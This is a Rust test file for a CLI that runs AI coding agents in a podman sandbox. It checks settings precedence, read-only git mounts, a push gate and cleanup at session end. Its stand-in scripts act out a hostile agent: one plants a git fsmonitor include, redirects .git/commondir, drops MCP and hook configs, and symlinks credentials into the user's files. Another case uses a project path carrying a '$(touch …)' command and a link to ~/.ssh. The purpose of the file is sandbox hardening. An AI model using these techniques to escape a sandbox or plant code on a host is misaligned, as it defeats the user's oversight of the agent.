// tests/pulsar.bats's cases 241 to 272: the agent sandbox, its settings, its
// mounts, its git and the MCP entries (a module of tests/pulsar.rs). Each
// runs as its bats case did, against the CLI the suite runs (PULSAR_CLI),
// with the agent harness of the later cases (crate::agents::pulsar_2): its
// sandbox_env is the bats one, the podman stand-in writing its arguments to
// PODMAN_LOG. A bare command of the bats case must succeed here too (t.ok).
// git is the host's: rust/pulsar-cli's own sandbox cases ran on a stand-in
// git until 2026-12-05, and what only they checked is here now (the exact
// wording, the tab in agent.conf, the FIFO at .git/commondir, the end on
// SIGTERM, what agent run refuses before it starts).

use crate::agents::pulsar_2::*;
use std::path::{Path, PathBuf};

/// A path as text.
fn s(p: &Path) -> String {
    p.display().to_string()
}

/// The arguments the podman stand-in was last run with, one a line.
fn podman_log(t: &Ctx) -> String {
    read(t.tmp.join("podman.args"))
}

/// Whether the podman stand-in's log has a line that is exactly this
fn logged(t: &Ctx, line: &str) -> bool {
    std::fs::read_to_string(t.tmp.join("podman.args")).is_ok_and(|l| has_line(&l, line))
}

/// Whether the podman stand-in was never run: it has no log
fn no_podman_run(t: &Ctx) -> bool {
    !exists(t.tmp.join("podman.args"))
}

/// A podman stand-in of the case's own, the script as the case's heredoc
/// expands it.
fn podman_stub(t: &Ctx, script: &str) {
    write_exec(t.p("STUB").join("podman"), script);
}

/// `jq -e <filter> <file>`, which must hold
fn jq_e(t: &Ctx, filter: &str, file: impl AsRef<Path>) {
    let f = s(file.as_ref());
    let o = t.run(t.tool("jq"), &["-e", filter, &f]);
    assert_eq!(o.status, 0, "jq -e {filter} {f}: {}\n{}", o.output, read(&f));
}

/// `"$PULSAR" agent run <agent> --sandbox`, its status and output
fn run_sandboxed(t: &Ctx, agent: &str) -> Out {
    t.pulsar(&["agent", "run", agent, "--sandbox"])
}

/// The setup every sandbox case starts with: a case, its sandbox_env, and
/// None when that skips (as root).
fn sandbox_case() -> Option<Ctx> {
    let mut t = Ctx::setup();
    if !t.sandbox_env() {
        return None;
    }
    // git, the case's and the CLI's, reads the repositories' configuration
    // and no other (HOME is the case's own folder already)
    t.set("GIT_CONFIG_GLOBAL", "/dev/null");
    t.set("GIT_CONFIG_SYSTEM", "/dev/null");
    Some(t)
}

/// image-steps' image_installs_rust: the rust stage's loop installs it at
/// /usr/libexec/pulsar/<name> (0755), and userland takes the rust stage's
/// /out
fn image_installs_rust(t: &Ctx, name: &str) -> bool {
    let cf = read(t.root.join("Containerfile"));
    let re = regex::Regex::new(&format!(r"^    for p in (.* )?{}( .*)?; do", regex::escape(name))).unwrap();
    cf.lines().any(|l| re.is_match(l))
        && cf.contains(r#"install -D -m 0755 "target/release/${p}" "/out/usr/libexec/pulsar/${p}""#)
        && has_line(&cf, "COPY --from=rust /out/ /")
}

/// mcp_stand_in: an executable that says how it was run. Its path.
fn mcp_stand_in(t: &Ctx) -> PathBuf {
    let f = t.tmp.join("pulsar-mcp");
    write_exec(&f, "#!/bin/sh\nprintf \"%s\\n\" \"args=$*\" \"cli=$PULSAR_CLI\" \"guide=$PULSAR_AGENTS_MD\"\n");
    f
}

fn chmod(p: impl AsRef<Path>, mode: u32) {
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(p, std::fs::Permissions::from_mode(mode)).unwrap();
}

#[test]
fn sandbox_settings_global_then_yours_for_the_project_and_the_repo_can_only_tighten() {
    let Some(mut t) = sandbox_case() else { return };
    let proj = t.p("PROJ");
    t.cd(&proj);
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(o.output.contains("sandbox  off  (default)"), "{}", o.output);
    t.ok(t.pulsar(&["agent", "sandbox", "on"]));
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(o.output.contains("sandbox  on  (global)"), "{}", o.output);
    let o = t.ok(t.pulsar(&["agent", "sandbox", "off", "--here"]));
    assert_eq!(o.output, format!("sandbox off for {}", s(&proj)));
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(o.output.contains("sandbox  off  (this project, yours)"), "{}", o.output);
    write(proj.join(".pulsar/agent.toml"), "sandbox = \"on\"\npush = \"branches\"\n");
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(o.output.contains("sandbox  on  (this project: .pulsar/agent.toml)"), "{}", o.output);
    assert!(o.output.contains("push     branches  (this project: .pulsar/agent.toml)"), "{}", o.output);
    // a repo file cannot loosen anything
    write(proj.join(".pulsar/agent.toml"), "sandbox = \"off\"\npush = \"on\"\n");
    t.ok(t.pulsar(&["agent", "sandbox", "on", "--here"]));
    t.ok(t.pulsar(&["agent", "sandbox", "push", "off", "--here"]));
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(o.output.contains("sandbox  on  (this project, yours)"), "{}", o.output);
    assert!(o.output.contains("push     off  (this project, yours)"), "{}", o.output);
    let o = t.pulsar(&["agent", "sandbox", "list"]);
    assert!(o.output.contains(&format!("sandbox  on        {}", s(&proj))), "{}", o.output);
    // the files, as they are written: the global setting, then yours for the project
    let conf = t.p("HOME").join(".config/pulsar");
    assert_eq!(read(conf.join("agent.conf")), "sandbox = on\n");
    assert_eq!(read(conf.join("agent-projects")), format!("sandbox\t{p}\ton\npush\t{p}\toff\n", p = s(&proj)));
    // a key under a table is not the setting; the global one says off, here it stays on
    write(proj.join(".pulsar/agent.toml"), "[other]\nsandbox = \"on\"\n");
    let o = t.ok(t.pulsar(&["agent", "sandbox", "off"]));
    assert_eq!(o.output, "sandbox off (global)\nhere it stays on: this project, yours");
}

// setting_resolve gives "value<TAB>source", and every caller cuts that at
// its first tab: a tab in a hand-written agent.conf value ends the value
// there. `sandbox = on<TAB># keep it on` is on, so agent run is sandboxed;
// `push = off<TAB># never push` is off, in the gate's mirror as well.
#[test]
fn a_tab_in_an_agent_conf_value_ends_the_value_there() {
    let Some(mut t) = sandbox_case() else { return };
    let home = t.p("HOME");
    t.cd(t.p("PROJ"));
    write(home.join(".config/pulsar/agent.conf"), "sandbox = on\t# keep it on\npush = off\t# never push\nwrap = off\t# y\n");
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(has_line(&o.output, "sandbox  on  (# keep it on\tglobal)"), "{}", o.output);
    assert!(has_line(&o.output, "push     off  (# never push\tglobal)"), "{}", o.output);
    assert!(o.output.contains("wrap     off  ("), "{}", o.output);
    let o = t.pulsar(&["agent", "run", "claude", "--", "hi"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains("push: off, through the gate"), "{}", o.output);
    assert_eq!(podman_log(&t).lines().last(), Some("hi"), "not run in the sandbox");
    // the one mirror the gate made says so too
    let mirrors: Vec<PathBuf> =
        std::fs::read_dir(home.join(".local/share/pulsar/gate")).unwrap().flatten().map(|e| e.path()).collect();
    assert_eq!(mirrors.len(), 1, "{mirrors:?}");
    assert_eq!(t.git(&["--git-dir", &s(&mirrors[0]), "config", "--get", "pulsar.push"]).output, "off");
}

#[test]
fn agent_run_no_sandbox_cannot_override_a_repo_that_says_sandbox() {
    let Some(mut t) = sandbox_case() else { return };
    let proj = t.p("PROJ");
    t.cd(&proj);
    write(proj.join(".pulsar/agent.toml"), "sandbox = \"on\"\n");
    let o = t.pulsar(&["agent", "run", "claude", "--no-sandbox"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains(".pulsar/agent.toml says to sandbox"), "{}", o.output);
    // however the file writes it: the refusal, whole, and nothing started
    for line in ["sandbox = \"on\"", "sandbox = 'on'   # keep it", "sandbox=on"] {
        write(proj.join(".pulsar/agent.toml"), &format!("{line}\n"));
        let o = t.pulsar(&["agent", "run", "claude", "--no-sandbox"]);
        assert_eq!(o.status, 1, "{line}");
        assert_eq!(
            o.output,
            "pulsar: this project's .pulsar/agent.toml says to sandbox agents; remove that line to run one unsandboxed here",
            "{line}"
        );
    }
    assert!(no_podman_run(&t));
}

#[test]
fn agent_run_no_sandbox_cannot_override_a_repo_that_says_sandbox_with_the_global_setting_on_too_however_the_file_writes_it() {
    let Some(mut t) = sandbox_case() else { return };
    let proj = t.p("PROJ");
    t.cd(&proj);
    t.ok(t.pulsar(&["agent", "sandbox", "on"]));
    for line in ["sandbox = \"on\"", "sandbox = 'on'   # keep it", "sandbox=on"] {
        write(proj.join(".pulsar/agent.toml"), &format!("{line}\n"));
        let o = t.pulsar(&["agent", "run", "claude", "--no-sandbox"]);
        assert!(o.status != 0 && o.output.contains(".pulsar/agent.toml says to sandbox"), "{line}: {}", o.output);
    }
    // a key under a table is not the setting
    write(proj.join(".pulsar/agent.toml"), "[other]\nsandbox = \"on\"\n");
    t.ok(t.pulsar(&["agent", "sandbox", "off"]));
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(o.output.contains("sandbox  off  (global)"), "{}", o.output);
}

#[test]
fn the_sandbox_pins_whats_above_its_read_only_git_mounts_and_mounts_refs_pulsar_config_worktree_and_worktrees_read_only() {
    let Some(mut t) = sandbox_case() else { return };
    let proj = t.p("PROJ");
    let p = s(&proj);
    t.cd(&proj);
    write(proj.join(".husky/_/pre-commit"), "#!/bin/sh\n");
    write(proj.join("inc/deep/git.inc"), "[core]\n");
    t.ok(t.git(&["config", "core.hooksPath", ".husky/_"]));
    t.ok(t.git(&["config", "include.path", "../inc/deep/git.inc"]));
    let o = run_sandboxed(&t, "claude");
    assert_eq!(o.status, 0, "{}", o.output);
    for m in [
        format!("{p}/.husky:{p}/.husky"),
        format!("{p}/.husky/_:{p}/.husky/_:ro"),
        format!("{p}/inc:{p}/inc"),
        format!("{p}/inc/deep:{p}/inc/deep"),
        format!("{p}/inc/deep/git.inc:{p}/inc/deep/git.inc:ro"),
        format!("{p}/.git/refs:{p}/.git/refs"),
        format!("{p}/.git/refs/pulsar:{p}/.git/refs/pulsar:ro"),
        format!("{p}/.git/config.worktree:{p}/.git/config.worktree:ro"),
        format!("{p}/.git/worktrees:{p}/.git/worktrees:ro"),
    ] {
        assert!(logged(&t, &m), "no {m} in {}", podman_log(&t));
    }
    // nothing above the project, and not the project itself again
    let home = s(&t.p("HOME"));
    assert!(!logged(&t, &format!("{home}/code:{home}/code")), "mounted above the project");
}

#[test]
fn the_sandboxs_end_runs_every_step_however_the_session_ended_a_gate_already_gone_a_folder_the_agent_made_read_only() {
    let Some(mut t) = sandbox_case() else { return };
    let proj = t.p("PROJ");
    let p = s(&proj);
    t.cd(&proj);
    let rt = t.get("XDG_RUNTIME_DIR").unwrap();
    // the stand-in ends the gate: pkill, linked beside it (the harmless
    // tools have none)
    for d in ["/usr/bin", "/bin"] {
        if Path::new(d).join("pkill").exists() {
            symlink(Path::new(d).join("pkill"), t.p("STUB").join("pkill"));
            break;
        }
    }
    podman_stub(
        &t,
        &format!(
            r#"#!/bin/sh
case "$1" in
    image) exit 0 ;;
    run) pkill -f "pulsar-agent-gate serve {rt}" 2>/dev/null; sleep 0.3
         printf '[core]\n\tfsmonitor = /x\n' > "{p}/local.inc"
         echo '{{}}' > "{p}/.mcp.json"
         printf '%s\n' /elsewhere > "{p}/.git/commondir"
         mkdir -p "{p}/.claude.from-sandbox/x"; chmod 500 "{p}/.claude.from-sandbox/x"
         mkdir -p "{p}/.claude"; echo '{{"hooks":1}}' > "{p}/.claude/settings.json"
         chmod 500 "{p}"
         exit 0 ;;
esac
"#
        ),
    );
    // the project's config names an include that isn't there yet
    t.ok(t.git(&["config", "include.path", "../local.inc"]));
    let o = run_sandboxed(&t, "claude");
    chmod(&proj, 0o700);
    assert!(!exists(proj.join("local.inc")) && exists(proj.join("local.inc.from-sandbox")), "include left: {}", o.output);
    let _ = t.bash(r#"chmod -R u+rwx "$1"/.claude.from-sandbox* 2>/dev/null || true"#, &[&p]);
    assert!(!exists(proj.join(".git/commondir")) && exists(proj.join(".git/commondir.from-sandbox")), "commondir left: {}", o.output);
    assert!(!exists(proj.join(".mcp.json")) && exists(proj.join(".mcp.json.from-sandbox")), ".mcp.json left: {}", o.output);
    // what was there under that name is kept, not deleted
    assert!(
        exists(proj.join(".claude.from-sandbox/settings.json")) && proj.join(".claude.from-sandbox.~1~/x").is_dir(),
        "{}",
        t.run(t.tool("ls"), &["-a", &p]).output
    );
}

#[test]
fn the_sandbox_refuses_a_project_whose_agent_config_is_a_link_a_mount_shows_what_it_points_at_and_finds_agent_config_in_any_folder() {
    let Some(mut t) = sandbox_case() else { return };
    let home = t.p("HOME");
    write(home.join(".ssh/id"), "secret\n");
    let proj = t.p("PROJ");
    let p = s(&proj);
    t.cd(&proj);
    symlink("../../.ssh", proj.join(".agents"));
    let o = run_sandboxed(&t, "claude");
    assert!(o.status != 0 && o.output.contains(".agents is a link to ../../.ssh"), "{}", o.output);
    assert!(no_podman_run(&t) || !podman_log(&t).contains(".ssh"), "{}", podman_log(&t));
    std::fs::remove_file(proj.join(".agents")).unwrap();
    // one a package already has is read-only in there; new ones anywhere go aside at the end
    mkdir(proj.join("node_modules/x"));
    write(proj.join("packages/a/.claude/settings.json"), "{}\n");
    let log = s(&t.tmp.join("podman.args"));
    podman_stub(
        &t,
        &format!(
            r#"#!/bin/sh
case "$1" in
    image) exit 0 ;;
    run) shift; for a in "$@"; do printf '%s\n' "$a"; done > "{log}"
         mkdir -p "{p}/packages/b"; echo '{{}}' > "{p}/packages/b/.mcp.json"
         printf 'lint-cmd: x\n' > "{p}/.aider.conf.yml"
         echo '{{}}' > "{p}/node_modules/x/.mcp.json"
         exit 0 ;;
esac
"#
        ),
    );
    let o = run_sandboxed(&t, "claude");
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(logged(&t, &format!("{p}/packages/a/.claude:{p}/packages/a/.claude:ro")), "{}", podman_log(&t));
    assert!(exists(proj.join("packages/b/.mcp.json.from-sandbox")) && !exists(proj.join("packages/b/.mcp.json")), "{}", o.output);
    assert!(exists(proj.join(".aider.conf.yml.from-sandbox")), "{}", o.output);
    assert!(exists(proj.join("packages/a/.claude/settings.json")));
    assert!(o.output.contains("created packages/b/.mcp.json; renamed to .mcp.json.from-sandbox"), "{}", o.output);
}

#[test]
fn pulsars_writes_into_the_sandboxs_home_dont_follow_a_link_the_agent_left_there_the_login_comes_back_only_as_a_real_file() {
    let Some(mut t) = sandbox_case() else { return };
    let home = t.p("HOME");
    let victim = t.tmp.join("victim");
    write(home.join(".claude/settings.json"), "{\"theme\":\"dark\"}\n");
    write(home.join(".claude/.credentials.json"), "{\"token\":\"old\"}\n");
    write(victim.join("keep"), "mine\n");
    write(victim.join("other.json"), "{\"a\":\"secret json\"}\n");
    let sh = home.join(".local/share/pulsar/sandbox/claude");
    mkdir(&sh);
    // the agent made its .claude a link to somewhere of the user's
    symlink(&victim, sh.join(".claude"));
    t.cd(t.p("PROJ"));
    let (v, shs) = (s(&victim), s(&sh));
    podman_stub(
        &t,
        &format!(
            r#"#!/bin/sh
case "$1" in
    image) exit 0 ;;
    run) # and in this session, the login a link to another JSON of the user's
         ln -sf "{v}/other.json" "{shs}/.claude/.credentials.json"; exit 0 ;;
esac
"#
        ),
    );
    let o = run_sandboxed(&t, "claude");
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!is_link(sh.join(".claude")) && sh.join(".claude").is_dir(), "still a link");
    assert!(!exists(victim.join("settings.json")) && read(victim.join("keep")) == "mine\n", "wrote through");
    let c = read(home.join(".claude/.credentials.json"));
    assert_eq!(c.trim_end(), "{\"token\":\"old\"}", "took {c}");
}

#[test]
fn sandbox_list_a_projects_path_is_shown_never_run_a_path_with_a_tab_or_a_line_break_is_no_project() {
    let Some(mut t) = sandbox_case() else { return };
    let home = s(&t.p("HOME"));
    let pwned = t.tmp.join("pwned");
    let odd = format!("{home}/code/a$(touch {})b", s(&pwned));
    mkdir(&odd);
    t.ok(t.git(&["init", "-q", &odd]));
    t.cd(&odd);
    t.ok(t.pulsar(&["agent", "sandbox", "on", "--here"]));
    let o = t.pulsar(&["agent", "sandbox", "list"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!exists(&pwned), "ran");
    assert!(o.output.contains(&odd), "{}", o.output);
    assert_eq!(o.output, format!("sandbox  on        {odd}"));
    let tab = format!("{home}/code/x\tallow");
    mkdir(&tab);
    t.ok(t.git(&["init", "-q", &tab]));
    t.cd(&tab);
    let o = t.pulsar(&["agent", "sandbox", "on", "--here"]);
    assert!(o.status != 0 && o.output.contains("tab or a line break"), "{}", o.output);
    assert_eq!(o.status, 1);
    assert_eq!(o.output, format!("pulsar: a path with a tab or a line break in it can't be a project's: '{home}/code/x\tallow'"));
}

/// A file's permission bits.
fn mode(p: impl AsRef<Path>) -> u32 {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(p).unwrap().permissions().mode() & 0o7777
}

// The settings files are the user's to write by hand. A key is what is
// before the first =, the spaces around the = dropped and nothing else (a
// space before the key or a tab before the = makes another key); a second =
// ends the value; the last line for a key counts. A rewrite takes out the
// key's lines, keeps every other line as it is written (one with no newline
// at the end of the file gets its newline) and leaves the file 0600.
#[test]
fn a_hand_written_settings_file_is_read_by_its_last_line_and_rewritten_with_its_other_lines_as_written() {
    let Some(mut t) = sandbox_case() else { return };
    let proj = t.p("PROJ");
    let p = s(&proj);
    t.cd(&proj);
    let conf = t.p("HOME").join(".config/pulsar");
    mkdir(&conf);
    write(
        conf.join("agent.conf"),
        " sandbox = on\nsandbox=off\npush\t= branches\npush = on = off\nsandbox\nallow = /etc\nallow = /usr:rw\nallow=/etc\nallow =  /var/tmp  \nwrap = off\n\nsandbox = on",
    );
    chmod(conf.join("agent.conf"), 0o644);
    let o = t.pulsar(&["agent", "sandbox"]);
    assert_eq!(
        o.output.lines().take(7).collect::<Vec<_>>(),
        [
            &format!("project  {p}")[..],
            "sandbox  on  (global)",
            "push     on  (global)",
            "allow    /etc",
            "allow    /usr:rw",
            "allow    /var/tmp  ",
            "wrap     off  (typing an agent's name in bash goes through pulsar agent run)"
        ],
        "{}",
        o.output
    );
    t.ok(t.pulsar(&["agent", "sandbox", "push", "branches"]));
    assert_eq!(
        read(conf.join("agent.conf")),
        " sandbox = on\nsandbox=off\npush\t= branches\nsandbox\nallow = /etc\nallow = /usr:rw\nallow=/etc\nallow =  /var/tmp  \nwrap = off\n\nsandbox = on\npush = branches\n"
    );
    assert_eq!(mode(conf.join("agent.conf")), 0o600);
    // the per-project file: a row is the key's and the project's, whatever follows its value
    write(
        conf.join("agent-projects"),
        &format!("sandbox\t{p}\ton\nallow\t{p}\t/etc:rw\nallow\t/other\t/usr\nsandbox\t/gone\toff\textra\n\nallow\t{p}\t/usr\nallow\t{p}\t/etc"),
    );
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(has_line(&o.output, "sandbox  on  (this project, yours)"), "{}", o.output);
    assert_eq!(
        o.output.lines().filter(|l| l.starts_with("allow ")).collect::<Vec<_>>(),
        ["allow    /etc", "allow    /usr:rw", "allow    /var/tmp  ", "allow    /etc:rw", "allow    /usr"],
        "{}",
        o.output
    );
    let o = t.ok(t.pulsar(&["agent", "sandbox", "allow", "/usr", "--here", "--rw"]));
    assert_eq!(o.output, format!("allowed into the sandbox for {p}: /usr (read-write)"));
    assert_eq!(
        read(conf.join("agent-projects")),
        format!("sandbox\t{p}\ton\nallow\t{p}\t/etc:rw\nallow\t/other\t/usr\nsandbox\t/gone\toff\textra\n\nallow\t{p}\t/etc\nallow\t{p}\t/usr:rw\n")
    );
    assert_eq!(mode(conf.join("agent-projects")), 0o600);
    // disallow: the path's lines in both files, every project's, read-only or read-write
    let o = t.ok(t.pulsar(&["agent", "sandbox", "disallow", "/etc"]));
    assert_eq!(o.output, "no longer allowed: /etc");
    assert_eq!(
        read(conf.join("agent.conf")),
        " sandbox = on\nsandbox=off\npush\t= branches\nsandbox\nallow = /usr:rw\nallow =  /var/tmp  \nwrap = off\n\nsandbox = on\npush = branches\n"
    );
    assert_eq!(
        read(conf.join("agent-projects")),
        format!("sandbox\t{p}\ton\nallow\t/other\t/usr\nsandbox\t/gone\toff\textra\n\nallow\t{p}\t/usr:rw\n")
    );
}

// The project's own file is the agent's to write: what is there in its
// place and is no plain file is not read, and holds no run. (timeout's 124:
// the FIFO was opened and waited on.)
#[test]
fn a_fifo_where_the_projects_agent_toml_goes_is_not_read_and_holds_no_run() {
    let Some(mut t) = sandbox_case() else { return };
    let proj = t.p("PROJ");
    t.cd(&proj);
    mkdir(proj.join(".pulsar"));
    t.ok(t.run(t.tool("mkfifo"), &[&s(&proj.join(".pulsar/agent.toml"))]));
    let cli = s(&t.pulsar);
    let t0 = std::time::Instant::now();
    let o = t.run(t.tool("timeout"), &["20", &cli, "agent", "sandbox"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has_line(&o.output, "sandbox  off  (default)"), "{}", o.output);
    assert!(t0.elapsed() < std::time::Duration::from_secs(4), "waited on the FIFO");
    // a link to a plain file is read as that file
    std::fs::remove_file(proj.join(".pulsar/agent.toml")).unwrap();
    write(proj.join("real.toml"), "sandbox = 'on' # yes\n[t]\nsandbox = \"off\"\n");
    std::os::unix::fs::symlink("../real.toml", proj.join(".pulsar/agent.toml")).unwrap();
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(has_line(&o.output, "sandbox  on  (this project: .pulsar/agent.toml)"), "{}", o.output);
}

#[test]
fn the_sandbox_refuses_to_show_an_agent_all_of_home() {
    let Some(mut t) = sandbox_case() else { return };
    t.cd(t.p("HOME"));
    let o = run_sandboxed(&t, "claude");
    assert_ne!(o.status, 0);
    assert!(o.output.contains("start it inside one"), "{}", o.output);
    assert_eq!(o.status, 1);
    assert_eq!(
        o.output,
        format!("pulsar: the sandbox shows the agent one project; start it inside one, not in {}", s(&t.p("HOME")))
    );
    assert!(no_podman_run(&t));
}

#[test]
fn a_sandboxed_agent_gets_the_project_read_only_git_internals_its_state_and_the_gate_not_home() {
    let Some(mut t) = sandbox_case() else { return };
    let home_p = t.p("HOME");
    let home = s(&home_p);
    mkdir(home_p.join(".claude"));
    write(home_p.join(".ssh/id_ed25519"), "secret\n");
    write(home_p.join(".gitconfig"), "[user]\n\tname = t\n");
    let proj = t.p("PROJ");
    let p = s(&proj);
    let up = s(&t.p("UPSTREAM"));
    t.cd(&proj);
    // as a session with no terminal starts it
    t.unset("TERM");
    let o = t.pulsar(&["agent", "run", "claude", "--sandbox", "--", "--version"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains(&format!("sandboxed: {p} and the paths you allowed are visible; push: on,")), "{}", o.output);
    assert!(
        o.output.contains(&format!("sandboxed: {p} and the paths you allowed are visible; push: on, through the gate")),
        "{}",
        o.output
    );
    let a = podman_log(&t);
    // its own home, not the real one
    assert!(logged(&t, &format!("{home}/.local/share/pulsar/sandbox/claude:{home}")), "{a}");
    assert!(logged(&t, &format!("{p}:{p}")));
    assert!(logged(&t, &format!("{p}/.git:{p}/.git")), "{a}");
    // the three settings git gets in there, and a terminal that asks nothing
    assert!(logged(&t, "GIT_CONFIG_COUNT=3"), "{a}");
    assert!(logged(&t, "TERM=dumb"), "{a}");
    assert!(logged(&t, &format!("{p}/.git/config:{p}/.git/config:ro")));
    assert!(logged(&t, &format!("{p}/.git/hooks:{p}/.git/hooks:ro")));
    assert!(!logged(&t, &format!("{home}/.claude:{home}/.claude")));
    assert!(logged(&t, &format!("{home}/.gitconfig:{home}/.gitconfig:ro")));
    assert!(!a.contains(".ssh"), "{a}");
    assert!(!a.contains("SSH_AUTH_SOCK"), "{a}");
    // origin's URL rewritten to the gate, in the env, not in the project
    let rt = t.get("XDG_RUNTIME_DIR").unwrap();
    assert!(logged(&t, "GIT_CONFIG_KEY_1=push.autoSetupRemote"), "{a}");
    assert!(logged(&t, &format!("{rt}/pulsar/gh:/usr/local/bin/gh:ro")), "{a}");
    assert!(logged(&t, &format!("GIT_CONFIG_VALUE_2={up}")), "{a}");
    assert!(
        a.lines().any(|l| l == "GIT_CONFIG_KEY_2=url.ext::/usr/libexec/pulsar/pulsar-agent-gate connect /run/pulsar-gate.sock %s origin.insteadOf"),
        "{a}"
    );
    // the sandbox's gh runs the gate as a program too
    assert!(has_line(&read(format!("{rt}/pulsar/gh")), r#"exec /usr/libexec/pulsar/pulsar-agent-gate gh /run/pulsar-gate.sock "$@""#));
    assert_eq!(t.git(&["-C", &p, "remote", "get-url", "origin"]).output, up);
    // the agent's own args, after the image
    assert_eq!(a.lines().last(), Some("--version"));
    // the gate is gone with the session
    let socks: Vec<_> = std::fs::read_dir(format!("{rt}/pulsar"))
        .map(|d| d.flatten().filter(|e| e.file_name().to_string_lossy().ends_with(".sock")).collect())
        .unwrap_or_default();
    assert!(socks.is_empty(), "{socks:?}");
}

#[test]
fn the_sandbox_runs_the_gate_the_image_installs_as_a_program_one_that_cant_be_run_is_not_staged() {
    let Some(mut t) = sandbox_case() else { return };
    let gate = t.gate_stand_in();
    chmod(&gate, 0o644);
    t.cd(t.p("PROJ"));
    let o = t.pulsar_with("PULSAR_GATE", &s(&gate), &["agent", "run", "claude", "--sandbox"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains(&format!("the push gate is not staged in this image ({})", s(&gate))), "{}", o.output);
    assert_eq!(o.status, 1);
    assert_eq!(o.output, format!("pulsar: the push gate is not staged in this image ({})", s(&gate)));
    assert!(no_podman_run(&t));
    // the front's own default, as sandbox.sh had it
    assert!(read(t.root.join("rust/pulsar-cli/src/sandbox.rs"))
        .contains(r#"gate_tool: common::env_or("PULSAR_GATE", "/usr/libexec/pulsar/pulsar-agent-gate"),"#));
    assert!(image_installs_rust(&t, "pulsar-agent-gate"));
}

#[test]
fn the_gate_pins_a_projects_remotes_once_and_says_when_the_projects_moved() {
    let Some(mut t) = sandbox_case() else { return };
    let p = s(&t.p("PROJ"));
    let up = s(&t.p("UPSTREAM"));
    t.cd(t.p("PROJ"));
    t.ok(run_sandboxed(&t, "claude"));
    let elsewhere = s(&t.tmp.join("elsewhere.git"));
    t.ok(t.git(&["-C", &p, "remote", "set-url", "origin", &elsewhere]));
    let o = run_sandboxed(&t, "claude");
    assert!(o.output.contains(&format!("origin is pinned to {up}, but the project now says {elsewhere}")), "{}", o.output);
    assert!(logged(&t, &format!("GIT_CONFIG_VALUE_2={up}")));
    t.ok(t.pulsar(&["agent", "sandbox", "repin"]));
    run_sandboxed(&t, "claude");
    assert!(logged(&t, &format!("GIT_CONFIG_VALUE_2={elsewhere}")), "{}", podman_log(&t));
}

#[test]
fn sandbox_allow_lets_one_path_in_read_only_unless_asked_and_never_all_of_home() {
    let Some(mut t) = sandbox_case() else { return };
    let home_p = t.p("HOME");
    let home = s(&home_p);
    mkdir(home_p.join(".local/share/tool"));
    write_exec(home_p.join(".local/bin/tool"), "#!/bin/sh\n");
    t.cd(t.p("PROJ"));
    let o = t.pulsar(&["agent", "sandbox", "allow", &home]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("allow the one file or folder"), "{}", o.output);
    assert_eq!(o.status, 1);
    let o = t.ok(t.pulsar(&["agent", "sandbox", "allow", &format!("{home}/.local/bin/tool")]));
    assert_eq!(o.output, format!("allowed into the sandbox: {home}/.local/bin/tool (read-only)"));
    let o = t.ok(t.pulsar(&["agent", "sandbox", "allow", &format!("{home}/.local/share/tool"), "--rw", "--here"]));
    assert_eq!(
        o.output,
        format!("allowed into the sandbox for {}: {home}/.local/share/tool (read-write)", s(&t.p("PROJ")))
    );
    let o = t.pulsar(&["agent", "sandbox", "allow", &format!("{home}/.ssh-not-there")]);
    assert_ne!(o.status, 0);
    assert_eq!((o.status, o.output), (1, format!("pulsar: no such path: {home}/.ssh-not-there")));
    t.ok(run_sandboxed(&t, "claude"));
    assert!(logged(&t, &format!("{home}/.local/bin/tool:{home}/.local/bin/tool:ro")));
    assert!(logged(&t, &format!("{home}/.local/share/tool:{home}/.local/share/tool")));
    assert!(podman_log(&t).lines().any(|l| l.starts_with(&format!("PATH={home}/.local/bin:"))));
    // the per-project one stays with its project
    let other = format!("{home}/code/other");
    mkdir(&other);
    t.ok(t.git(&["init", "-q", &other]));
    t.cd(&other);
    t.ok(run_sandboxed(&t, "claude"));
    assert!(!podman_log(&t).contains("share/tool"));
    let o = t.ok(t.pulsar(&["agent", "sandbox", "disallow", &format!("{home}/.local/bin/tool")]));
    assert_eq!(o.output, format!("no longer allowed: {home}/.local/bin/tool"));
    t.ok(run_sandboxed(&t, "claude"));
    assert!(!podman_log(&t).contains("bin/tool"));
}

#[test]
fn a_claude_hook_that_runs_a_tool_from_home_gets_the_allow_line_to_fix_it() {
    let Some(mut t) = sandbox_case() else { return };
    let home_p = t.p("HOME");
    let home = s(&home_p);
    write_exec(home_p.join(".local/bin/rtk"), "#!/bin/sh\n");
    write(
        home_p.join(".claude/settings.json"),
        "{\"hooks\":{\"PreToolUse\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"rtk hook claude\"}]}]}}\n",
    );
    t.cd(t.p("PROJ"));
    // PATH="${HOME}/.local/bin:${PATH}"
    let run = |t: &Ctx| {
        let mut c = t.cmd(&t.pulsar, &["agent", "run", "claude", "--sandbox"]);
        c.env("PATH", format!("{home}/.local/bin:{}", t.path()));
        t.run_cmd(c)
    };
    let o = run(&t);
    let a = format!("your claude hooks run rtk ({home}/.local/bin/rtk)");
    let b = format!("pulsar agent sandbox allow {home}/.local/bin/rtk");
    assert!(o.output.find(&a).is_some_and(|i| o.output[i + a.len()..].contains(&b)), "{}", o.output);
    t.ok(t.pulsar(&["agent", "sandbox", "allow", &format!("{home}/.local/bin/rtk")]));
    let o = run(&t);
    assert!(!o.output.contains("your claude hooks run"), "{}", o.output);
}

#[test]
fn a_sandboxed_agy_gets_its_settings_rules_and_skills_its_mcp_config_without_the_hosts_pulsar_entry_and_no_updater() {
    let Some(mut t) = sandbox_case() else { return };
    write_exec(t.p("STUB").join("agy"), "#!/bin/sh\nexit 0\n");
    let home_p = t.p("HOME");
